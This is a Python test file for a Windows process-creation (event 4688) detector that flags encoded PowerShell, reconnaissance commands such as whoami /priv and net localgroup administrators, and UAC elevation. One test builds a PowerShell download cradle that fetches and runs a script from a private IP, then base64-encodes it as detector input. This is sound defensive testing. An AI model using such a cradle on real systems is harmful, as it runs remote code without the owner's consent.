"""Tests for the 4688 command-line signals (event shapes copied from the 2026-12-16 live session in ES)."""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
from windows_cmdline_signals import is_encoded_powershell, is_user_elevation, recon_kinds, summarize_4688  # noqa: E402


def ev(cmd="", proc="", code="4688", **ed):
    return {"event": {"code": code}, "process": {"command_line": cmd},
            "winlog": {"event_data": {"NewProcessName": proc, **ed}}}


PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
ENC = ev('"' + PS + '" -NoProfile -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABzAGUAbgB0AGkAbgBlAGwAXwBkAGUAbQBvAF8AYQBsAGUAcgB0AA==', PS)


def test_encoded_powershell_detected_short_flag_too():
    assert is_encoded_powershell(ENC)
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a.ps1')"
    import base64
    b64 = base64.b64encode(cradle.encode("utf-16-le")).decode()
    assert is_encoded_powershell(ev(PS + " -enc " + b64, PS))
    assert not is_encoded_powershell(ev(PS + " -Command Invoke-Expression $cmd", PS))  # automation pattern on this PC


def test_benign_powershell_not_flagged():
    assert not is_encoded_powershell(ev(PS + " -ExecutionPolicy Bypass -File D:\\x\\verify_all_phases.ps1", PS))
    assert not is_encoded_powershell(ev(PS + " -Command Get-Content a.txt -Encoding utf8", PS))
    assert not is_encoded_powershell(ev("cmd.exe /c echo -enc AAAAAAAAAAAAAAAAAAAAAA", r"C:\Windows\System32\cmd.exe"))


def test_recon_kinds_from_session():
    cmds = ['"C:\\Windows\\system32\\whoami.exe" /priv', '"C:\\Windows\\system32\\whoami.exe" /groups',
            '"C:\\Windows\\system32\\net.exe" localgroup administrators', '"C:\\Windows\\system32\\systeminfo.exe"',
            '"C:\\Windows\\system32\\ipconfig.exe" /all', "net user"]
    kinds = set().union(*(recon_kinds(ev(c)) for c in cmds))
    assert kinds == {"whoami", "net_group", "systeminfo", "ipconfig_all", "net_user"}
    assert recon_kinds(ev("ipconfig")) == set() and recon_kinds(ev("whoami")) == set()


def test_uac_elevation_subject_machine_target_user():
    up = ev("", PS, SubjectUserName="DESKTOP-839O98J$", TargetUserName="IT STOCK",
            TokenElevationType="TokenElevationTypeFull (2)", MandatoryLabel="S-1-16-12288")
    assert is_user_elevation(up)
    sys_proc = ev("", "x", SubjectUserName="DESKTOP-839O98J$", TargetUserName="-",
                  TokenElevationType="TokenElevationTypeDefault (1)", MandatoryLabel="S-1-16-16384")
    assert not is_user_elevation(sys_proc)


def test_summarize_ignores_other_event_codes():
    s = summarize_4688([ENC, ev('whoami /priv'), ev('whoami /priv', code="4624")])
    assert s == {"encoded_ps_4688": 1, "recon_kinds": ["whoami"], "elevation_4688": 0}


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            print("PASS", name)
